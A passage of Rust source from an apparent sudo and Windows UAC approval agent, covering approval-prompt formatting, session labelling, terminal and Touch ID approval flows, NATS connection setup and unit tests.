        head = command_head(request, true);
    }
    let command = if let Some(edit) = request
        .execution
        .as_ref()
        .and_then(|context| context.edit.as_ref())
    {
        format!(
            "{} (editor {})",
            quote_argv(&edit.files),
            format_editor(&request.command, &edit.editor_argv)
        )
    } else {
        let argv = quote_argv(&request.argv);
        if argv.is_empty() {
            request.command.clone()
        } else if request.argv[0] == request.command {
            argv
        } else {
            format!("{} (argv {argv})", request.command)
        }
    };
    let omitted = !request.env.is_empty()
        || !request.pid_chain.is_empty()
        || request.tty.is_some()
        || request.execution.as_ref().is_some_and(|context| {
            (compact
                && (context.caller_cwd.is_some() || context.summary().encode_utf16().count() > 42))
                || context.runas_groups.is_some()
                || context.chroot.is_some()
                || context.selinux_role.is_some()
                || context.selinux_type.is_some()
                || context.apparmor_profile.is_some()
        });
    sheet_reason(
        &head,
        &escape_for_terminal(&command),
        session_name_for(request).as_deref(),
        omitted,
        raw,
    )
}

/// Count UTF-16 units as `NSString` does, without splitting a surrogate pair.
fn truncate_chars(value: &str, limit: usize) -> String {
    if value.encode_utf16().count() <= limit {
        return value.to_owned();
    }
    let mut room = limit.saturating_sub(1);
    let mut text = String::new();
    for character in value.chars() {
        let Some(left) = room.checked_sub(character.len_utf16()) else {
            break;
        };
        text.push(character);
        room = left;
    }
    text.push('…');
    text
}

/// Names the session a request came from, using only fields carried on the
/// request itself — the agent never reads the requesting host's live
/// process table. First match wins:
///
/// 1. The request's `session` field, which the hook resolves on the host
///    from an `OSHIOKI_SESSION` entry in the caller's original environment
///    — see `session_label` in `hook/src/main.rs`. Absent when the hook
///    predates this field (0.1.4 and earlier), in which case the remaining
///    rules apply exactly as before.
/// 2. An `OSHIOKI_SESSION` environment entry, which a user can export in a
///    shell or terminal tab to label it (documented in `docs/configuration.md`).
///    Kept as a fallback for an old hook that bound the environment but
///    never resolved `session` itself.
/// 3. The nearest "interesting" ancestor in `pid_chain` — entries are
///    `"pid:comm"` pairs (see `pid_chain_darwin`/`pid_chain_linux` in
///    `hook/src/main.rs`), so a process name like `claude`, `codex`, or
///    `tmux` is usable directly; shells and `sudo` itself are skipped as
///    uninteresting. Rendered as `comm[pid]` (e.g. `claude[44930]`) so two
///    concurrent agent sessions on the same host are distinguishable, while
///    staying short enough for the reason's character budget.
/// 4. The tty's basename (e.g. `ttys004`), if the request carries one.
///
/// `None` when nothing resolves, in which case the reason drops the prefix
/// entirely rather than show a blank label.
fn session_name_for(request: &oshioki_protocol::RequestV1) -> Option<String> {
    if let Some(session) = request.session.as_ref().filter(|value| !value.is_empty()) {
        return Some(escape_for_terminal(session));
    }
    if let Some(entry) = request
        .env
        .iter()
        .rev()
        .find(|entry| entry.name == "OSHIOKI_SESSION" && !entry.value.is_empty())
    {
        return Some(escape_for_terminal(&entry.value));
    }
    if let Some((pid, comm)) = request.pid_chain.iter().find_map(|entry| {
        let (pid, comm) = entry.split_once(':')?;
        is_interesting_session_process(comm).then_some((pid, comm))
    }) {
        return Some(escape_for_terminal(&format!("{comm}[{pid}]")));
    }
    if let Some(tty) = &request.tty
        && let Some(basename) = tty.rsplit('/').next().filter(|value| !value.is_empty())
    {
        return Some(escape_for_terminal(basename));
    }
    None
}

/// Whether a `pid_chain` process name is worth naming a session after.
/// Shells, `sudo` itself, and init/daemon wrappers say nothing a user would
/// recognize as "their" session; an agent harness or multiplexer name does.
fn is_interesting_session_process(comm: &str) -> bool {
    !matches!(
        comm,
        "sudo"
            | "sh"
            | "bash"
            | "zsh"
            | "dash"
            | "fish"
            | "login"
            | "sshd"
            | "systemd"
            | "launchd"
            | "init"
    )
}

/// The reason's cap for a system-owned biometric prompt. `LocalAuthentication`
/// wraps a long reason across lines on the sheet rather than truncating it
/// outright (confirmed on-device with a two-line reason under the previous,
/// tighter cap), so this is set with headroom for host, user, and a short
/// command rather than the bare id-and-hash the sheet used to show. Still
/// conservative pending a longer on-device check of how many lines look
/// reasonable.
const MAX_APPROVAL_REASON_CHARS: usize = 160;

/// Test helper for the short reason generated from a semantically valid
/// request. Production paths use the exact retained bytes directly.
#[cfg(test)]
fn approval_reason(request: &oshioki_protocol::RequestV1) -> String {
    approval_reason_for_raw(request, &request.raw_json().unwrap())
}

fn terminal_approval_summary(request: &oshioki_protocol::RequestV1) -> String {
    use std::fmt::Write as _;
    let mut details = String::new();
    for line in execution_details(request) {
        let _ = writeln!(details, "  {}", escape_for_terminal(&line));
    }
    let session = session_name_for(request)
        .map(|name| format!("  session: {name}\n"))
        .unwrap_or_default();
    if let Some(edit) = request
        .execution
        .as_ref()
        .and_then(|context| context.edit.as_ref())
    {
        return format!(
            "sudoedit on {}: {} (uid {}) wants to edit as {}:\n  files: {}\n  editor (as {}): {}\n  cwd: {}\n{details}  tty: {}\n  callers: {}\n{session}{}",
            escape_for_terminal(&request.host),
            escape_for_terminal(&request.user),
            request.uid,
            runas_label(request.runas_uid),
            escape_for_terminal(&quote_argv(&edit.files)),
            escape_for_terminal(&request.user),
            escape_for_terminal(&format_editor(&request.command, &edit.editor_argv)),
            escape_for_terminal(&request.cwd),
            escape_for_terminal(request.tty.as_deref().unwrap_or("unknown")),
            escape_for_terminal(&request.pid_chain.join(" <- ")),
            format_env(request),
        );
    }
    format!(
        "sudo on {}: {} (uid {}) wants to run as {}: {}\n  argv: {}\n  cwd: {}\n{details}  tty: {}\n  callers: {}\n{session}{}",
        escape_for_terminal(&request.host),
        escape_for_terminal(&request.user),
        request.uid,
        runas_label(request.runas_uid),
        escape_for_terminal(&request.command),
        escape_for_terminal(&quote_argv(&request.argv)),
        escape_for_terminal(&request.cwd),
        escape_for_terminal(request.tty.as_deref().unwrap_or("unknown")),
        escape_for_terminal(&request.pid_chain.join(" <- ")),
        format_env(request),
    )
}

/// The complete bound environment as approver-visible lines, empty when the
/// request carries none. The terminal is scrollable, so hiding a suffix or
/// summarizing entries would let an unreviewed value affect execution.
fn format_env(request: &oshioki_protocol::RequestV1) -> String {
    use std::fmt::Write as _;
    let mut shown = String::new();
    for (index, entry) in request.env.iter().enumerate() {
        let _ = writeln!(
            shown,
            "  env[{index}] {}={}",
            escape_for_terminal(&entry.name),
            escape_for_terminal(&entry.value)
        );
    }
    shown
}

/// What the terminal said to one sudo authentication.
#[derive(Debug, PartialEq, Eq)]
enum AuthenticationAnswer {
    Authenticate,
    Skipped,
    Expired,
}

/// What the terminal said to one Windows UAC elevation request.
#[derive(Debug, PartialEq, Eq)]
enum UacAnswer {
    Approve,
    Deny,
    Skipped,
    Expired,
}

/// The terminal prompt, serialized across concurrent requests.
///
/// Stdin is read by one long-lived task feeding a channel. A reader started
/// per prompt would outlive a timed-out prompt and swallow the answer meant
/// for the next one.
struct Prompter {
    lines: Mutex<mpsc::Receiver<String>>,
}

impl Prompter {
    /// Reads lines from stdin. The returned receiver fires when the reader
    /// reaches end of file, which with a closed stdin happens at startup.
    fn from_stdin() -> (Self, oneshot::Receiver<()>) {
        Self::from_reader(io::BufReader::new(io::stdin()))
    }

    fn from_reader(reader: impl BufRead + Send + 'static) -> (Self, oneshot::Receiver<()>) {
        let (sender, receiver) = mpsc::channel(8);
        let (closed_sender, closed_receiver) = oneshot::channel();
        std::thread::spawn(move || {
            for line in reader.lines() {
                let Ok(line) = line else { break };
                if sender.blocking_send(line).is_err() {
                    return;
                }
            }
            let _ = closed_sender.send(());
        });
        (Self::new(receiver), closed_receiver)
    }

    fn new(lines: mpsc::Receiver<String>) -> Self {
        Self {
            lines: Mutex::new(lines),
        }
    }

    /// Asks the terminal about one request. Any answer other than `y` denies.
    ///
    /// Returns `None` when `expires_at` passes first, either while queued
    /// behind another prompt or while waiting for an answer: the request is
    /// dead by then and the caller must not sign anything for it. Lines typed
    /// before the prompt appeared are discarded, so a stale answer never
    /// decides a later request.
    async fn ask(&self, request_id: &str, summary: &str, expires_at: i64) -> Result<Option<bool>> {
        let mut lines = self.lines.lock().await;
        let Some(remaining) = remaining_until(expires_at) else {
            return Ok(None);
        };
        while lines.try_recv().is_ok() {}
        print!(
            "{}",
            prompt_output(request_id, summary, io::stdout().is_terminal())
        );
        io::stdout().flush()?;
        match tokio::time::timeout(remaining, lines.recv()).await {
            Ok(Some(answer)) => Ok(Some(answer.trim().eq_ignore_ascii_case("y"))),
            Ok(None) => bail!("stdin closed"),
            Err(_) => {
                println!("\nrequest expired before it was answered");
                Ok(None)
            }
        }
    }

    /// Asks the terminal about one sudo authentication. The only answer is
    /// the affirmative one: an empty line authenticates, and anything else —
    /// a stray word, a dismissal, the deadline — skips.
    ///
    /// Anything but `Authenticate` means publish nothing, which on this lane
    /// is how the host is told to ask for a password instead. There
    /// is deliberately no way to answer "no" here: a refusal that travelled
    /// as a message would be a way to fail an authentication the operator
    /// never saw.
    async fn ask_authentication(
        &self,
        request_id: &str,
        summary: &str,
        expires_at: i64,
    ) -> Result<AuthenticationAnswer> {
        let mut lines = self.lines.lock().await;
        let Some(remaining) = remaining_until(expires_at) else {
            return Ok(AuthenticationAnswer::Expired);
        };
        while lines.try_recv().is_ok() {}
        print!(
            "{}",
            authentication_prompt_output(request_id, summary, io::stdout().is_terminal())
        );
        io::stdout().flush()?;
        match tokio::time::timeout(remaining, lines.recv()).await {
            Ok(Some(answer)) if answer.trim().is_empty() => Ok(AuthenticationAnswer::Authenticate),
            Ok(Some(_)) => Ok(AuthenticationAnswer::Skipped),
            Ok(None) => bail!("stdin closed"),
            Err(_) => {
                println!("\nauthentication request expired before it was answered");
                Ok(AuthenticationAnswer::Expired)
            }
        }
    }

    /// Asks the terminal about one Windows UAC elevation request.
    /// `y` approves, `n` emits an explicit ECDH-MAC denial, and anything else
    /// skips without denying so another enrolled device can still answer.
    async fn ask_uac(&self, request_id: &str, summary: &str, expires_at: i64) -> Result<UacAnswer> {
        let mut lines = self.lines.lock().await;
        let Some(remaining) = remaining_until(expires_at) else {
            return Ok(UacAnswer::Expired);
        };
        while lines.try_recv().is_ok() {}
        print!(
            "{}",
            uac_prompt_output(request_id, summary, io::stdout().is_terminal())
        );
        io::stdout().flush()?;
        match tokio::time::timeout(remaining, lines.recv()).await {
            Ok(Some(answer)) => {
                let trimmed = answer.trim();
                if trimmed.eq_ignore_ascii_case("y") || trimmed.eq_ignore_ascii_case("yes") {
                    Ok(UacAnswer::Approve)
                } else if trimmed.eq_ignore_ascii_case("n") || trimmed.eq_ignore_ascii_case("no") {
                    Ok(UacAnswer::Deny)
                } else {
                    Ok(UacAnswer::Skipped)
                }
            }
            Ok(None) => bail!("stdin closed"),
            Err(_) => {
                println!("\nWindows UAC request expired before it was answered");
                Ok(UacAnswer::Expired)
            }
        }
    }
}

/// What one terminal prompt may print. Stdout backs the persistent agent log
/// when launchd runs the agent, so the request summary — user, command,
/// arguments, directory, callers — is only rendered to a live terminal.
/// Anywhere else the opaque request id is all that is printed: an operator
/// answering there is approving blind, and the log must not carry the
/// request to make it readable.
fn prompt_output(request_id: &str, summary: &str, stdout_is_terminal: bool) -> String {
    if stdout_is_terminal {
        format!("{summary}Approve? [y/N] ")
    } else {
        format!(
            "request {} needs an answer, but stdout is not a terminal: \
             no request details are shown here\nApprove? [y/N] ",
            escape_for_terminal(request_id)
        )
    }
}

/// What one authentication prompt may print. Same rule as the command lane:
/// the summary is rendered only to a live terminal, because stdout is the
/// persistent agent log under launchd and an authentication's context —
/// account, service, tty, invocation — does not belong in it.
fn authentication_prompt_output(
    request_id: &str,
    summary: &str,
    stdout_is_terminal: bool,
) -> String {
    if stdout_is_terminal {
        format!("{summary}[Enter to authenticate, anything else / timeout to skip] ")
    } else {
        format!(
            "authentication request {} needs an answer, but stdout is not a terminal: \
             no request details are shown here\n[Enter to authenticate, anything else / \
             timeout to skip] ",
            escape_for_terminal(request_id)
        )
    }
}

fn uac_prompt_output(request_id: &str, summary: &str, stdout_is_terminal: bool) -> String {
    if stdout_is_terminal {
        format!("{summary}[y to approve, n to deny, Enter/other to skip] ")
    } else {
        format!(
            "Windows UAC request {} needs an answer, but stdout is not a terminal: \
             no request details are shown here\n[y to approve, n to deny, Enter/other to skip] ",
            escape_for_terminal(request_id)
        )
    }
}

/// Reads an environment variable with empty counting as unset, so generated
/// files can carry blank values without changing the transport set.
fn env_nonempty(name: &str) -> Option<String> {
    std::env::var(name).ok().filter(|value| !value.is_empty())
}

/// Connection options from the environment, validated up front so a
/// misconfiguration fails fast even when the connect itself is retried.
fn nats_connect_options() -> Result<async_nats::ConnectOptions> {
    let url = env_nonempty("NATS_URL").context("NATS_URL is not set")?;
    let mut options = async_nats::ConnectOptions::new().ignore_discovered_servers();
    // Half a credential is a misconfiguration, not a request for an anonymous
    // connection; the hook and the server both require the pair.
    match (env_nonempty("NATS_USER"), env_nonempty("NATS_PASS")) {
        (Some(user), Some(pass)) => options = options.user_and_password(user, pass),
        (None, None) => {}
        _ => bail!("set both NATS_USER and NATS_PASS, or neither"),
    }
    check_nats_url(
        &url,
        allow_plaintext_nats(std::env::var(ALLOW_PLAINTEXT_NATS_ENV).ok().as_deref()),
    )
    .context("invalid NATS_URL")?;
    // Require TLS on tls:// URLs alongside ignore_discovered_servers so a
    // server cannot downgrade or redirect the connection.
    if nats_url_is_tls(&url) {
        options = options.require_tls(true);
    }
    Ok(options)
}

/// One attempt, for the pairing flow: a user waiting at a terminal wants the
/// failure now, not a background retry.
async fn connect_nats() -> Result<async_nats::Client> {
    let url = env_nonempty("NATS_URL").context("NATS_URL is not set")?;
    nats_connect_options()?
        .connect(&url)
        .await
        .context("connect to NATS")
}

/// Reconnect backoff: one second per attempt, capped at fifteen. Short
/// enough that a returning network is joined well inside the hook's
/// deadline, long enough that a laptop off the VPN does not log every
/// few seconds forever.
fn reconnect_delay(attempts: usize) -> std::time::Duration {
    std::time::Duration::from_secs(attempts.clamp(1, 15) as u64)
}

fn now() -> i64 {
    time::OffsetDateTime::now_utc().unix_timestamp()
}

/// The native Mac approval lanes and their lock and cancellation adapters.
#[cfg(target_os = "macos")]
mod mac {
    use std::sync::Arc;

    use anyhow::Result;
    use oshioki_agent::{
        Identity, MacApproval, OpenedRequest, OpenedUacRequest,
        approval_view::ApprovalView,
        ledger::LocalOutcome,
        touchid::{AttemptError, Outcome, PromptCancel, ScreenLock, TouchIdPrompt},
    };
    use oshioki_enclave::SignError;
    use oshioki_protocol::{
        AuthDecisionV1, DecisionV1, OpenedAuthRequestV1, UacDecisionV1, escape_for_terminal,
    };
    use tracing::{error, info};

    use super::{
        PendingApproval, approval_reason_for_raw, authentication_reason_for_raw, uac_reason_for_raw,
    };

    /// The login session's lock state, read fresh each time it is asked for.
    pub struct Screen;

    impl ScreenLock for Screen {
        fn is_locked(&self) -> bool {
            oshioki_enclave::approval_screen_is_locked()
        }
    }

    /// Dismisses the sheet the agent's own signing key is showing.
    pub struct Canceller(pub Arc<Identity>);

    impl PromptCancel for Canceller {
        fn begin(&self) -> u64 {
            self.0.begin_prompt()
        }
        fn cancel(&self, attempt: u64) {
            self.0.cancel_prompt(attempt);
        }
    }

    /// Asks for one command approval. Only a completed signature produces
    /// a decision to publish.
    #[cfg(test)]
    pub async fn decide(
        prompt: &TouchIdPrompt,
        identity: &Arc<Identity>,
        opened: &OpenedRequest,
        approval: Option<&PendingApproval>,
    ) -> Result<LocalOutcome<DecisionV1>> {
        decide_with_context(
            prompt,
            identity,
            opened,
            approval,
            super::CommandPromptContext::default(),
        )
        .await
    }

    enum AsyncFilterOutcome {
        Evaluated(oshioki_agent::safety_filter::FilterEvaluation),
        Unavailable { filter_name: String, detail: String },
    }

    #[derive(Default)]
    struct SharedAsyncFilter {
        outcome: Option<AsyncFilterOutcome>,
        applied_to_initial_view: bool,
    }

    #[allow(clippy::too_many_lines)]
    pub async fn decide_with_context(
        prompt: &TouchIdPrompt,
        identity: &Arc<Identity>,
        opened: &OpenedRequest,
        approval: Option<&PendingApproval>,
        context: super::CommandPromptContext,
    ) -> Result<LocalOutcome<DecisionV1>> {
        use std::sync::atomic::Ordering;

        let request = &opened.request;
        let reason = approval_reason_for_raw(request, &opened.raw);
        let expires_at = request.expires_at;
        let resolved_opener = resolve_opener_action(
            context.verified_settings.as_ref(),
            context.is_local_socket,
            request.origin.as_ref(),
            &request.host,
            &request.user,
            request.session.as_deref(),
        );
        let mut initial_view = ApprovalView::command(request);
        if let Some((label, _)) = &resolved_opener {
            initial_view = initial_view.with_opener_label(label);
        }
        let shared_async = Arc::new(std::sync::Mutex::new(SharedAsyncFilter::default()));
        let (session_tx, mut session_rx) = tokio::sync::watch::channel(0u64);
        let mut session_tx_opt = None;
        let annotate_task = match context.filter {
            super::PromptFilterState::None => None,
            super::PromptFilterState::Evaluated(eval) => {
                initial_view = initial_view.with_filter_evaluation(&eval);
                None
            }
            super::PromptFilterState::Unavailable {
                filter_name,
                detail,
            } => {
                initial_view = initial_view.with_filter_unavailable(&filter_name, &detail);
                None
            }
            super::PromptFilterState::AnnotateAsync(config) => {
                initial_view = initial_view.with_filter_checking(&config.filter.name);
                session_tx_opt = Some(session_tx);
                let req_clone = request.clone();
                let shared_for_task = Arc::clone(&shared_async);
                let eval_slot = Arc::clone(&context.async_eval_slot);
                let cancel_flag = Arc::new(std::sync::atomic::AtomicBool::new(false));
                let task_cancel = Arc::clone(&cancel_flag);
                let handle = tokio::spawn(async move {
                    let outcome = oshioki_agent::safety_filter::evaluate_with_options(
                        &config,
                        &req_clone,
                        Some(task_cancel),
                        None,
                    )
                    .await;
                    let update_payload = match outcome {
                        Ok(eval) => {
                            let strip = oshioki_agent::approval_view::format_filter_strip(&eval);
                            if let Ok(mut guard) = eval_slot.lock() {
                                *guard = Some(eval.clone());
                            }
                            if let Ok(mut guard) = shared_for_task.lock() {
                                guard.outcome = Some(AsyncFilterOutcome::Evaluated(eval));
                            }
                            strip
                        }
                        Err(error) => {
                            tracing::warn!(
                                filter = %escape_for_terminal(&config.filter.name),
                                error = %escape_for_terminal(&error.to_string()),
                                "background safety filter annotation unavailable"
                            );
                            let detail = "Safety filter unavailable; review carefully.".to_owned();
                            let title =
                                format!("{} unavailable", escape_for_terminal(&config.filter.name));
                            if let Ok(mut guard) = shared_for_task.lock() {
                                guard.outcome = Some(AsyncFilterOutcome::Unavailable {
                                    filter_name: config.filter.name.clone(),
                                    detail: detail.clone(),
                                });
                            }
                            ("warn".to_owned(), title, detail, String::new())
                        }
                    };
                    // Event-driven wait (zero polling): wakes immediately when
                    // `ReviewSession::new()` fires `on_session_ready(id)` or
                    // exits cleanly if the request ends before presenting.
                    let mut session_id = *session_rx.borrow_and_update();
                    while session_id == 0 {
                        if session_rx.changed().await.is_err() {
                            return;
                        }
                        session_id = *session_rx.borrow_and_update();
                    }
                    let already_rendered = shared_for_task
                        .lock()
                        .is_ok_and(|guard| guard.applied_to_initial_view);
                    if !already_rendered {
                        let (tone, title, summary, signals) = update_payload;
                        oshioki_enclave::update_review_filter(
                            session_id, &tone, &title, &summary, &signals,
                        );
                    }
                });
                Some((handle, cancel_flag))
            }
        };
        let opener_callback = resolved_opener.map(|(_, cb)| cb);
        let initial_view = std::sync::Mutex::new(Some(initial_view));
        let sign = {
            let (identity, opened) = (Arc::clone(identity), opened.clone());
            let shared_for_sign = Arc::clone(&shared_async);
            let on_session_ready: Option<Arc<dyn Fn(u64) + Send + Sync>> =
                session_tx_opt.map(|tx| {
                    Arc::new(move |id: u64| {
                        let _ = tx.send(id);
                    }) as Arc<dyn Fn(u64) + Send + Sync>
                });
            move |attempt| {
                let mut view = initial_view
                    .lock()
                    .ok()
                    .and_then(|mut slot| slot.take())
                    .unwrap_or_else(|| ApprovalView::command(&opened.request));
                if let Ok(mut guard) = shared_for_sign.lock()
                    && let Some(outcome) = &guard.outcome
                {
                    view = match outcome {
                        AsyncFilterOutcome::Evaluated(eval) => view.with_filter_evaluation(eval),
                        AsyncFilterOutcome::Unavailable {
                            filter_name,
                            detail,
                        } => view.with_filter_unavailable(filter_name, detail),
                    };
                    guard.applied_to_initial_view = true;
                }
                let prompt = MacApproval {
                    view,
                    sheet_reason: &reason,
                    expires_at,
                    attempt,
                    on_open_origin: opener_callback.clone(),
                    on_session_ready: on_session_ready.clone(),
                };
                identity.approve_mac(&opened, prompt).map_err(classify)
            }
        };
        let result = prompt
            .ask_gated(&request.request_id, expires_at, approval, sign)
            .await;
        if let Some((handle, cancel_flag)) = annotate_task {
            cancel_flag.store(true, Ordering::Release);
            handle.abort();
        }
        match &result {
            // Dismissal carries no signature, and an unsigned denial is
            // indistinguishable from a forgery: the hook fails closed at
            // the deadline instead.
            Ok(
                Outcome::Approved(_)
                | Outcome::Denied
                | Outcome::ExplicitlyDenied
                | Outcome::Unreviewed,
            ) => {}
            Ok(Outcome::Expired) => {
                info!(
                    request_id = %escape_for_terminal(&request.request_id),
                    host = %escape_for_terminal(&request.host),
                    "request expired unanswered"
                );
            }
            Err(error) => {
                // Presentation or signing failed. There is no operator verdict.
                error!(
                    request_id = %escape_for_terminal(&request.request_id),
                    error = %escape_for_terminal(&format!("{error:#}")),
                    "native approval failed"
                );
            }
        }
        Ok(LocalOutcome::from_prompt(result))
    }

    /// Asks for contextual sudo authentication. A dismissal publishes
    /// nothing and the host's PAM stack can ask for a password.
    #[cfg(test)]
    pub async fn authenticate(
        prompt: &TouchIdPrompt,
        identity: &Arc<Identity>,
        opened: &OpenedAuthRequestV1,
        approval: Option<&PendingApproval>,
    ) -> Result<LocalOutcome<AuthDecisionV1>> {
        authenticate_with_state(prompt, identity, opened, approval, None, false).await
    }

    pub async fn authenticate_with_state(
        prompt: &TouchIdPrompt,
        identity: &Arc<Identity>,
        opened: &OpenedAuthRequestV1,
        approval: Option<&PendingApproval>,
        verified_settings: Option<&oshioki_agent::VerifiedSettingsBytes>,
        is_local_socket: bool,
    ) -> Result<LocalOutcome<AuthDecisionV1>> {
        let request = &opened.request;
        let reason = authentication_reason_for_raw(request, &opened.raw);
        let expires_at = request.expires_at;
        let resolved_opener = resolve_opener_action(
            verified_settings,
            is_local_socket,
            request.submitted.origin.as_ref(),
            &request.trusted.host,
            request
                .trusted
                .invoking_user
                .as_deref()
                .unwrap_or(&request.trusted.pam_user),
            request.submitted.session.as_deref(),
        );
        let opener_label = resolved_opener.as_ref().map(|(label, _)| label.clone());
        let opener_callback = resolved_opener.map(|(_, cb)| cb);
        let sign = {
            let (identity, opened) = (Arc::clone(identity), opened.clone());
            move |attempt| {
                let mut view = ApprovalView::authentication(&opened.request);
                if let Some(label) = &opener_label {
                    view = view.with_opener_label(label);
                }
                let prompt = MacApproval {
                    view,
                    sheet_reason: &reason,
                    expires_at,
                    attempt,
                    on_open_origin: opener_callback.clone(),
                    on_session_ready: None,
                };
                identity.authenticate_mac(&opened, prompt).map_err(classify)
            }
        };
        let result = prompt
            .ask_gated(&request.request_id, expires_at, approval, sign)
            .await;
        match &result {
            Ok(
                Outcome::Approved(_)
                | Outcome::Denied
                | Outcome::ExplicitlyDenied
                | Outcome::Unreviewed,
            ) => {}
            Ok(Outcome::Expired) => {
                info!(
                    request_id = %escape_for_terminal(&request.request_id),
                    host = %escape_for_terminal(&request.trusted.host),
                    "authentication request expired unanswered"
                );
            }
            Err(error) => {
                error!(
                    request_id = %escape_for_terminal(&request.request_id),
                    error = %escape_for_terminal(&format!("{error:#}")),
                    "native approval failed"
                );
            }
        }
        Ok(LocalOutcome::from_prompt(result))
    }

    /// Asks for one Windows UAC elevation approval. Only an explicit Deny
    /// button click emits an ECDH-MAC `UacDecisionV1::Deny` (without Touch ID);
    /// Escape, Touch ID sheet cancellation, or expiry publishes nothing so
    /// another enrolled device (such as a phone) can still answer.
    pub async fn decide_uac(
        prompt: &TouchIdPrompt,
        identity: &Arc<Identity>,
        opened: &OpenedUacRequest,
        approval: Option<&PendingApproval>,
    ) -> Result<LocalOutcome<UacDecisionV1>> {
        let request = &opened.request;
        let reason = uac_reason_for_raw(request, &opened.raw);
        let expires_at = request.expires_at;
        let sign = {
            let (identity, opened) = (Arc::clone(identity), opened.clone());
            move |attempt| {
                let prompt = MacApproval {
                    view: ApprovalView::windows_uac(&opened.request),
                    sheet_reason: &reason,
                    expires_at,
                    attempt,
                    on_open_origin: None,
                    on_session_ready: None,
                };
                identity.approve_uac_mac(&opened, prompt).map_err(classify)
            }
        };
        let result = prompt
            .ask_gated(&request.request_id, expires_at, approval, sign)
            .await;
        match result {
            Ok(Outcome::Approved(decision)) => Ok(LocalOutcome::Signed(decision)),
            Ok(Outcome::ExplicitlyDenied) => {
                let denial = identity.build_uac_deny(opened)?;
                Ok(LocalOutcome::Signed(denial))
            }
            Ok(Outcome::Denied) => Ok(LocalOutcome::Dismissed),
            Ok(Outcome::Unreviewed) => Ok(LocalOutcome::Unreviewed),
            Ok(Outcome::Expired) => {
                info!(
                    request_id = %escape_for_terminal(&request.request_id),
                    host = %escape_for_terminal(&request.trusted.host),
                    "Windows UAC request expired unanswered"
                );
                Ok(LocalOutcome::Expired)
            }
            Err(error) => {
                error!(
                    request_id = %escape_for_terminal(&request.request_id),
                    error = %escape_for_terminal(&format!("{error:#}")),
                    "native Windows UAC approval failed"
                );
                Ok(LocalOutcome::Failed)
            }
        }
    }

    fn resolve_opener_action(
        verified_settings: Option<&oshioki_agent::VerifiedSettingsBytes>,
        is_local_socket: bool,
        origin: Option<&oshioki_protocol::OriginRefV1>,
        host: &str,
        user: &str,
        session: Option<&str>,
    ) -> Option<(String, Arc<dyn Fn() + Send + Sync>)> {
        let verified = verified_settings?;
        let origin = origin?;
        let openers_bytes = verified.openers_bytes.as_deref()?;
        let openers_cfg =
            oshioki_agent::openers::OpenersConfig::from_verified_bytes(openers_bytes).ok()?;
        let resolved = openers_cfg.resolve(origin)?;
        let explicit_alias = verified
            .filter_bytes
            .as_deref()
            .and_then(|raw| {
                oshioki_agent::safety_filter::SafetyFilterConfig::from_verified_bytes(raw).ok()
            })
            .and_then(|cfg| cfg.explicit_opener_host(host));
        // Only requests arriving over this approver's own local Unix socket
        // count as local (preventing a remote NATS requester from spoofing
        // `request.host` to match this Mac's hostname). Every remote NATS
        // request requires an explicit `opener_host` entry in the signed config.
        let mapped_host = if is_local_socket {
            explicit_alias.unwrap_or_else(|| host.to_owned())
        } else {
            explicit_alias?
        };
        if !oshioki_agent::openers::valid_mapped_host(&mapped_host) {
            return None;
        }
        let label = resolved.label.clone();
        let payload = oshioki_agent::openers::OpenerPayload {
            version: 1,
            kind: origin.kind.clone(),
            target: origin.target.clone(),
            host: host.to_owned(),
            mapped_host,
            user: user.to_owned(),
            session: session.map(str::to_owned),
            is_local: is_local_socket,
        };
        let callback: Arc<dyn Fn() + Send + Sync> = Arc::new(move || {
            if let Err(error) = oshioki_agent::openers::invoke_opener(&resolved, &payload) {
                tracing::warn!(
                    opener = %escape_for_terminal(&resolved.kind),
                    error = %escape_for_terminal(&format!("{error:#}")),
                    "session opener failed"
                );
            }
        });
        Some((label, callback))
    }

    /// Distinguish dismissal, explicit deny, and expiry from a presentation or
    /// signing error.
    fn classify(error: anyhow::Error) -> AttemptError {
        match error.downcast_ref::<SignError>() {
            Some(SignError::Canceled) => AttemptError::Canceled,
            Some(SignError::ExplicitlyDenied) => AttemptError::ExplicitlyDenied,
            Some(SignError::Expired) => AttemptError::Expired,
            _ => AttemptError::Failed(error),
        }
    }

    #[cfg(test)]
    mod tests {
        use std::sync::Arc;

        use anyhow::{Result, anyhow};
        use oshioki_agent::ledger::{Decision, LocalOutcome, ReceiptOutcome};
        use oshioki_agent::touchid::{AttemptError, PromptCancel, ScreenLock, TouchIdPrompt};
        use oshioki_enclave::SignError;
        use oshioki_protocol::{ApproveNativeV1, DecisionV1};

        use super::super::now;
        use super::classify;

        struct Unlocked;

        impl ScreenLock for Unlocked {
            fn is_locked(&self) -> bool {
                false
            }
        }

        struct NoSheet;

        impl PromptCancel for NoSheet {
            fn begin(&self) -> u64 {
                1
            }

            fn cancel(&self, _attempt: u64) {}
        }

        /// What a receipt says when the approval window, or its fallback
        /// sheet, ends in `signed`. This is the path [`super::decide`] takes,
        /// with nothing on screen.
        async fn recorded(signed: Result<DecisionV1>) -> ReceiptOutcome {
            let prompt = TouchIdPrompt::new(Box::new(Unlocked), Arc::new(NoSheet));
            let sign = move |_| signed.map_err(classify);
            let result = prompt.ask_numbered("req-1", now() + 60, sign).await;
            (&LocalOutcome::from_prompt(result)).into()
        }

        #[tokio::test]
        async fn every_window_ending_has_its_own_receipt() {
            let approval = DecisionV1::ApproveNative(ApproveNativeV1 {
                version: 1,
                request_id: "req-1".into(),
                device_fingerprint: "this-mac".into(),
                signature: String::new(),
            });
            assert_eq!(
                recorded(Ok(approval)).await,
                ReceiptOutcome::Signed(Decision::Approve)
            );
            // The native review window reported cancellation.
            assert_eq!(
                recorded(Err(SignError::Canceled.into())).await,
                ReceiptOutcome::Dismissed
            );
            // The window closed itself at the deadline, before the agent's own
            // timer: the request here still has a minute left.
            assert_eq!(
                recorded(Err(SignError::Expired.into())).await,
                ReceiptOutcome::Expired
            );
            // Touch ID or the enclave failed. Nobody refused anything.
            for error in [
                SignError::Failed(anyhow!("embedded authentication failed")).into(),
                anyhow!("no answer from the signer"),
            ] {
                assert!(matches!(classify(error), AttemptError::Failed(_)));
            }
            assert_eq!(
                recorded(Err(SignError::Failed(anyhow!("refused")).into())).await,
                ReceiptOutcome::NoDecision
            );
        }
    }
}

#[cfg(test)]
mod tests {
    use super::{
        AuthenticationAnswer, Claim, Cli, Decider, LocalOutcome, MAX_APPROVAL_REASON_CHARS,
        MAX_IN_FLIGHT_REQUESTS, Pairing, Prompter, Relay, RequestAdmission, RequestOutcome, Verb,
        approval_reason, authentication_prompt_output, authentication_reason,
        authentication_summary, bind_socket, decide, decide_authentication, dispatch_nats_request,
        format_env, load_or_create_with, now, payload_hash, prompt_output, quote_argv, runas_label,
